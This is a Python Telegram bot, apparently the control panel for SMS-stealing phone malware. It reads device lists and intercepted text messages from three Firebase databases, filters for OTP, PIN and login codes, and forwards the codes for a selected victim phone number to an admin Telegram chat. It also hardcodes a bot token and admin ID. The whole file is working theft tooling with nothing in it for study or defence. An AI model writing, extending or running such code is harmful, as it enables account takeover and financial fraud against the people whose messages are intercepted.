import requests
import time
import json
import threading
import re
from datetime import datetime, timedelta
from collections import defaultdict
import logging

# ==================== LOGGING ====================
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ==================== CONFIG ====================
BOT_TOKEN = "8988896491:AAHIWJiy0rV_TkaPwu3KVkqG0_k73NQPYtg"
ADMIN_ID = 713914937

# ✅ UPDATED — Only 3 Alive Firebase
FIREBASES = [
    "https://badalpaji-default-rtdb.firebaseio.com",
    "https://ayan-5581d-default-rtdb.firebaseio.com",
    "https://jeko-c11ef-default-rtdb.firebaseio.com"
]

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

# ==================== STATE ====================
selected_number = None
device_to_numbers = defaultdict(list)
number_to_devices = defaultdict(list)
all_numbers = set()
number_status = {}  # number → "online" / "offline"
seen_otp_keys = set()
last_check_time = {}
otp_cache = defaultdict(list)
firebase_status = {}  # url → {"alive": bool, "last_check": time, "error": str}
pending_commands = {}

# ==================== TELEGRAM HELPERS ====================
def tg(method, payload=None, timeout=15):
    for attempt in range(3):
        try:
            url = f"{API}/{method}"
            if payload:
                r = requests.post(url, json=payload, timeout=timeout)
            else:
                r = requests.get(url, timeout=timeout)
            if r.status_code == 200:
                return r.json()
            logger.warning(f"TG error {method}: {r.status_code}")
        except Exception as e:
            logger.error(f"TG attempt {attempt+1}: {e}")
            time.sleep(1)
    return None

def send(chat_id, text, reply_markup=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if reply_markup:
        payload["reply_markup"] = reply_markup
    return tg("sendMessage", payload)

def edit(chat_id, msg_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": msg_id,
        "text": text,
        "parse_mode": "HTML"
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    return tg("editMessageText", payload)

def answer_cb(cb_id):
    tg("answerCallbackQuery", {"callback_query_id": cb_id})

def delete_message(chat_id, msg_id):
    tg("deleteMessage", {"chat_id": chat_id, "message_id": msg_id})

# ==================== FIREBASE HEALTH CHECK ====================
def check_firebase_health(url):
    """Check if Firebase is alive and has data"""
    try:
        start = time.time()
        r = requests.get(f"{url}/.json", timeout=8)
        response_time = time.time() - start
        
        if r.status_code == 200:
            data = r.json()
            if data and isinstance(data, dict):
                clients = data.get("clients", {})
                incoming = data.get("profex_incoming", {})
                client_count = len(clients) if isinstance(clients, dict) else 0
                msg_count = 0
                if isinstance(incoming, dict):
                    for msgs in incoming.values():
                        if isinstance(msgs, dict):
                            msg_count += len(msgs)
                
                firebase_status[url] = {
                    "alive": True,
                    "last_check": datetime.now(),
                    "response_time": response_time,
                    "clients": client_count,
                    "messages": msg_count,
                    "error": None
                }
                return True, client_count, msg_count
            else:
                firebase_status[url] = {
                    "alive": False,
                    "last_check": datetime.now(),
                    "response_time": response_time,
                    "error": "No data"
                }
                return False, 0, 0
        else:
            firebase_status[url] = {
                "alive": False,
                "last_check": datetime.now(),
                "error": f"HTTP {r.status_code}"
            }
            return False, 0, 0
    except Exception as e:
        firebase_status[url] = {
            "alive": False,
            "last_check": datetime.now(),
            "error": str(e)[:50]
        }
        return False, 0, 0

# ==================== DATA FETCH — WITH AUTO STATUS ====================
def fetch_all_data(force=False):
    """Fetch all numbers with auto online/offline detection"""
    global device_to_numbers, number_to_devices, all_numbers, number_status
    
    device_to_numbers = defaultdict(list)
    number_to_devices = defaultdict(list)
    all_numbers = set()
    number_status = {}
    
    # First, check all Firebase health
    for url in FIREBASES:
        alive, clients, msgs = check_firebase_health(url)
        logger.info(f"Firebase {url}: alive={alive}, clients={clients}, msgs={msgs}")
    
    for url in FIREBASES:
        if not firebase_status.get(url, {}).get("alive", False):
            continue
            
        try:
            r = requests.get(f"{url}/clients.json", timeout=10)
            if r.status_code != 200:
                continue
            data = r.json()
            if not isinstance(data, dict):
                continue
            
            for device_id, info in data.items():
                if not isinstance(info, dict):
                    continue
                
                # Extract numbers
                numbers = []
                for key in ["number", "phone", "phoneNumber", "msisdn", "phone_number", "mobile"]:
                    val = info.get(key)
                    if val:
                        num = str(val).replace("+", "").replace(" ", "").replace("-", "").strip()
                        if len(num) >= 9 and num.isdigit():
                            numbers.append(num)
                
                # Check nested
                for key, val in info.items():
                    if isinstance(val, (str, int, float)):
                        num = str(val).replace("+", "").replace(" ", "").replace("-", "").strip()
                        if len(num) >= 9 and num.isdigit():
                            numbers.append(num)
                
                numbers = list(set(numbers))
                if numbers:
                    device_to_numbers[device_id].extend(numbers)
                    for num in numbers:
                        number_to_devices[num].append(device_id)
                        all_numbers.add(num)
                        
        except Exception as e:
            logger.error(f"Fetch error {url}: {e}")
            continue
    
    # Deduplicate
    device_to_numbers = {k: list(set(v)) for k, v in device_to_numbers.items()}
    number_to_devices = {k: list(set(v)) for k, v in number_to_devices.items()}
    all_numbers = set(all_numbers)
    
    # Check online status for each number
    for num in all_numbers:
        status = check_number_online(num)
        number_status[num] = status
    
    online = [num for num, status in number_status.items() if status == "online"]
    offline = [num for num, status in number_status.items() if status == "offline"]
    
    return online, offline

def check_number_online(number):
    """Check if a number is online by checking all its devices"""
    devices = number_to_devices.get(number, [])
    if not devices:
        return "offline"
    
    for url in FIREBASES:
        if not firebase_status.get(url, {}).get("alive", False):
            continue
        try:
            for device_id in devices:
                r = requests.get(f"{url}/clients/{device_id}/status.json", timeout=5)
                if r.status_code == 200 and r.json() is True:
                    return "online"
        except:
            continue
    return "offline"

# ==================== OTP FETCH — ONLY NEW ====================
def fetch_otps_for_number(number):
    """Fetch only NEW OTPs for a specific number"""
    new_otps = []
    devices = number_to_devices.get(number, [])
    if not devices:
        return []
    
    last_time = last_check_time.get(number, datetime.now() - timedelta(minutes=2))
    
    for url in FIREBASES:
        if not firebase_status.get(url, {}).get("alive", False):
            continue
        try:
            r = requests.get(f"{url}/profex_incoming.json", timeout=10)
            if r.status_code != 200:
                continue
            data = r.json()
            if not isinstance(data, dict):
                continue
            
            for device_id, messages in data.items():
                if device_id not in devices:
                    continue
                if not isinstance(messages, dict):
                    continue
                
                for msg_id, msg in messages.items():
                    if not isinstance(msg, dict):
                        continue
                    
                    # Parse time
                    msg_time_str = msg.get("time", "")
                    msg_time = None
                    for fmt in ["%d-%m-%Y | %H:%M", "%Y-%m-%d %H:%M:%S", "%d/%m/%Y %H:%M", "%H:%M %d-%m-%Y"]:
                        try:
                            msg_time = datetime.strptime(msg_time_str, fmt)
                            break
                        except:
                            continue
                    
                    if not msg_time:
                        msg_time = datetime.now()
                    
                    if msg_time <= last_time:
                        continue
                    
                    text = msg.get("text", "")
                    sender = msg.get("sender", "Unknown")
                    
                    # OTP detection
                    otp_keywords = ["OTP", "CODE", "PIN", "PASSWORD", "VERIFICATION", "LOGIN", "AUTH"]
                    is_otp = any(kw in text.upper() for kw in otp_keywords)
                    
                    code_match = re.search(r'\b\d{4,8}\b', text)
                    if code_match:
                        is_otp = True
                    
                    if is_otp:
                        unique_key = f"{device_id}_{msg_id}_{msg_time.timestamp()}"
                        if unique_key not in seen_otp_keys:
                            seen_otp_keys.add(unique_key)
                            new_otps.append({
                                "text": text,
                                "sender": sender,
                                "time": msg_time_str,
                                "device": device_id[:8],
                                "timestamp": msg_time,
                                "firebase": url.replace("https://", "").replace("-default-rtdb.firebaseio.com", "")
                            })
        except Exception as e:
            logger.error(f"OTP fetch error {url}: {e}")
            continue
    
    if new_otps:
        last_check_time[number] = max([o["timestamp"] for o in new_otps])
    else:
        last_check_time[number] = datetime.now()
    
    return new_otps

# ==================== ADVANCED UI KEYBOARDS ====================
def main_menu():
    status = f"✅ {selected_number}" if selected_number else "❌ None"
    online_count = len([n for n, s in number_status.items() if s == "online"])
    offline_count = len([n for n, s in number_status.items() if s == "offline"])
    total = len(all_numbers)
    
    return {
        "inline_keyboard": [
            [{"text": f"🟢 Online ({online_count})", "callback_data": "online"}],
            [{"text": f"⚫ Offline ({offline_count})", "callback_data": "offline"}],
            [{"text": f"📋 All Numbers ({total})", "callback_data": "all"}],
            [{"text": f"📌 Selected: {status}", "callback_data": "status"}],
            [{"text": "🔄 Refresh All", "callback_data": "refresh"}],
            [{"text": "📊 Firebase Health", "callback_data": "health"}],
            [{"text": "📜 OTP History", "callback_data": "history"}]
        ]
    }

def numbers_keyboard(numbers, prefix, page=0, search=""):
    if search:
        numbers = [n for n in numbers if search in n]
    
    total = len(numbers)
    per_page = 12
    start = page * per_page
    end = min(start + per_page, total)
    page_numbers = numbers[start:end]
    
    buttons = []
    
    if not search:
        buttons.append([{"text": "🔍 Search", "callback_data": f"search_{prefix}"}])
    
    for num in page_numbers:
        is_selected = num == selected_number
        status_icon = "🟢" if number_status.get(num) == "online" else "⚫"
        label = f"{'✅ ' if is_selected else ''}{status_icon} {num}"
        buttons.append([{"text": label, "callback_data": f"select_{num}"}])
    
    nav = []
    if page > 0:
        nav.append({"text": "⬅️", "callback_data": f"page_{prefix}_{page-1}"})
    nav.append({"text": f"{page+1}/{ (total + per_page - 1)//per_page if total else 1 }", "callback_data": "noop"})
    if end < total:
        nav.append({"text": "➡️", "callback_data": f"page_{prefix}_{page+1}"})
    if nav:
        buttons.append(nav)
    
    buttons.append([{"text": f"🔙 Main Menu ({total} numbers)", "callback_data": "menu"}])
    return {"inline_keyboard": buttons}

def health_keyboard():
    buttons = []
    for url, status in firebase_status.items():
        icon = "🟢" if status.get("alive") else "🔴"
        name = url.replace("https://", "").replace("-default-rtdb.firebaseio.com", "")[:20]
        buttons.append([{"text": f"{icon} {name}", "callback_data": f"fb_{url}"}])
    buttons.append([{"text": "🔄 Check All", "callback_data": "check_fb"}])
    buttons.append([{"text": "🔙 Main Menu", "callback_data": "menu"}])
    return {"inline_keyboard": buttons}

# ==================== OTP MONITOR THREAD ====================
def otp_monitor():
    global selected_number
    logger.info("OTP Monitor started...")
    while True:
        try:
            if selected_number:
                otps = fetch_otps_for_number(selected_number)
                for otp in otps:
                    text = f"🔐 <b>NEW OTP</b>\n\n"
                    text += f"📱 <b>Number:</b> <code>{selected_number}</code>\n"
                    text += f"📤 <b>From:</b> {otp['sender']}\n"
                    text += f"⏰ <b>Time:</b> {otp['time']}\n"
                    text += f"🔥 <b>Firebase:</b> {otp['firebase']}\n\n"
                    text += f"<b>Message:</b>\n<code>{otp['text']}</code>"
                    send(ADMIN_ID, text)
                    otp_cache[selected_number].append(otp)
                    if len(otp_cache[selected_number]) > 50:
                        otp_cache[selected_number] = otp_cache[selected_number][-50:]
        except Exception as e:
            logger.error(f"OTP Monitor error: {e}")
        time.sleep(3)

# ==================== MAIN BOT ====================
def main():
    global selected_number
    logger.info("🔥 Advanced OTP Panel Started...")
    
    threading.Thread(target=otp_monitor, daemon=True).start()
    
    online, offline = fetch_all_data()
    send(ADMIN_ID, "<b>🔥 Advance OTP Panel</b>\n\nSelect a number to monitor OTPs", main_menu())
    
    offset = 0
    while True:
        try:
            res = tg("getUpdates", {"offset": offset, "timeout": 25})
            if not res or not res.get("ok"):
                time.sleep(2)
                continue
            
            for update in res.get("result", []):
                offset = update["update_id"] + 1
                
                if "callback_query" in update:
                    cb = update["callback_query"]
                    if cb["message"]["chat"]["id"] != ADMIN_ID:
                        continue
                    
                    chat_id = cb["message"]["chat"]["id"]
                    msg_id = cb["message"]["message_id"]
                    data = cb["data"]
                    
                    answer_cb(cb["id"])
                    
                    if data == "menu":
                        edit(chat_id, msg_id, "<b>🔥 Main Menu</b>", main_menu())
                    
                    elif data in ["online", "offline", "refresh", "all"]:
                        edit(chat_id, msg_id, "⏳ Fetching...")
                        online, offline = fetch_all_data()
                        all_nums = sorted(list(all_numbers))
                        
                        if data == "online":
                            text = f"<b>🟢 ONLINE ({len(online)})</b>\n\nSelect:"
                            kb = numbers_keyboard(online, "online")
                        elif data == "offline":
                            text = f"<b>⚫ OFFLINE ({len(offline)})</b>\n\nSelect:"
                            kb = numbers_keyboard(offline, "offline")
                        elif data == "refresh":
                            text = f"<b>🔄 Refreshed</b>\n\n🟢 Online: {len(online)}\n⚫ Offline: {len(offline)}\n📋 Total: {len(all_nums)}"
                            kb = main_menu()
                        else:
                            text = f"<b>📋 ALL ({len(all_nums)})</b>\n\nSelect:"
                            kb = numbers_keyboard(all_nums, "all")
                        
                        edit(chat_id, msg_id, text, kb)
                    
                    elif data.startswith("page_"):
                        parts = data.split("_")
                        prefix = parts[1]
                        page = int(parts[2])
                        
                        if prefix == "online":
                            nums = [n for n, s in number_status.items() if s == "online"]
                        elif prefix == "offline":
                            nums = [n for n, s in number_status.items() if s == "offline"]
                        else:
                            nums = sorted(list(all_numbers))
                        
                        text = f"<b>{'🟢 ONLINE' if prefix == 'online' else '⚫ OFFLINE' if prefix == 'offline' else '📋 ALL'} ({len(nums)})</b>\n\nSelect:"
                        edit(chat_id, msg_id, text, numbers_keyboard(nums, prefix, page))
                    
                    elif data.startswith("select_"):
                        number = data.replace("select_", "")
                        selected_number = number
                        seen_otp_keys.clear()
                        last_check_time[number] = datetime.now() - timedelta(minutes=1)
                        
                        edit(chat_id, msg_id, 
                             f"✅ <b>Number Selected</b>\n\n<code>{number}</code>\n\n📱 Monitoring OTPs...\nStatus: {number_status.get(number, 'unknown')}",
                             main_menu())
                    
                    elif data == "status":
                        online = [n for n, s in number_status.items() if s == "online"]
                        offline = [n for n, s in number_status.items() if s == "offline"]
                        status_text = f"<b>📊 Status</b>\n\n"
                        status_text += f"✅ Selected: <code>{selected_number or 'None'}</code>\n"
                        status_text += f"🟢 Online: {len(online)}\n"
                        status_text += f"⚫ Offline: {len(offline)}\n"
                        status_text += f"📋 Total: {len(all_numbers)}\n"
                        status_text += f"🔥 Firebase: {len([s for s in firebase_status.values() if s.get('alive')])}/{len(FIREBASES)} alive"
                        edit(chat_id, msg_id, status_text, main_menu())
                    
                    elif data == "health":
                        text = "<b>🔥 Firebase Health</b>\n\n"
                        for url, status in firebase_status.items():
                            icon = "🟢" if status.get("alive") else "🔴"
                            name = url.replace("https://", "").replace("-default-rtdb.firebaseio.com", "")
                            text += f"{icon} <code>{name}</code>\n"
                            if status.get("alive"):
                                text += f"   ⏱️ {status.get('response_time', 0):.2f}s | 📦 {status.get('clients', 0)} clients\n"
                            else:
                                text += f"   ❌ {status.get('error', 'Unknown error')}\n"
                            text += "\n"
                        edit(chat_id, msg_id, text, health_keyboard())
                    
                    elif data.startswith("fb_"):
                        url = data.replace("fb_", "")
                        status = firebase_status.get(url, {})
                        alive = status.get("alive", False)
                        text = f"<b>📊 Firebase Details</b>\n\n"
                        text += f"URL: <code>{url}</code>\n"
                        text += f"Status: {'🟢 ALIVE' if alive else '🔴 DEAD'}\n"
                        if alive:
                            text += f"⏱️ Response: {status.get('response_time', 0):.2f}s\n"
                            text += f"📦 Clients: {status.get('clients', 0)}\n"
                            text += f"💬 Messages: {status.get('messages', 0)}\n"
                        else:
                            text += f"❌ Error: {status.get('error', 'Unknown')}\n"
                        text += f"🕐 Last Check: {status.get('last_check', datetime.now()).strftime('%H:%M:%S')}"
                        edit(chat_id, msg_id, text, health_keyboard())
                    
                    elif data == "check_fb":
                        edit(chat_id, msg_id, "⏳ Checking all Firebase...")
                        for url in FIREBASES:
                            check_firebase_health(url)
                        text = "<b>✅ Firebase Check Complete</b>\n\n"
                        alive = len([s for s in firebase_status.values() if s.get("alive")])
                        text += f"🟢 Alive: {alive}\n🔴 Dead: {len(FIREBASES) - alive}"
                        edit(chat_id, msg_id, text, health_keyboard())
                    
                    elif data == "history":
                        if not selected_number:
                            edit(chat_id, msg_id, "❌ No number selected.", main_menu())
                            continue
                        otps = otp_cache.get(selected_number, [])[-10:]
                        if not otps:
                            edit(chat_id, msg_id, f"📭 No OTP history for {selected_number}", main_menu())
                            continue
                        text = f"📜 <b>Last {len(otps)} OTPs</b>\n\n"
                        for i, otp in enumerate(reversed(otps), 1):
                            text += f"{i}. {otp['sender']} — {otp['time']}\n   <code>{otp['text'][:40]}...</code>\n\n"
                        edit(chat_id, msg_id, text, main_menu())
                    
                    elif data == "noop":
                        pass
                
                elif "message" in update:
                    msg = update["message"]
                    if msg["chat"]["id"] == ADMIN_ID:
                        text = msg.get("text", "")
                        if text == "/start":
                            send(ADMIN_ID, "<b>🔥 Advance OTP Panel</b>\n\nSelect number to monitor", main_menu())
                        elif text.startswith("/check"):
                            send(ADMIN_ID, "⏳ Checking Firebase...")
                            for url in FIREBASES:
                                check_firebase_health(url)
                            send(ADMIN_ID, "✅ Done", main_menu())
        
        except Exception as e:
            logger.error(f"Main loop: {e}")
            time.sleep(3)

if __name__ == "__main__":
    main()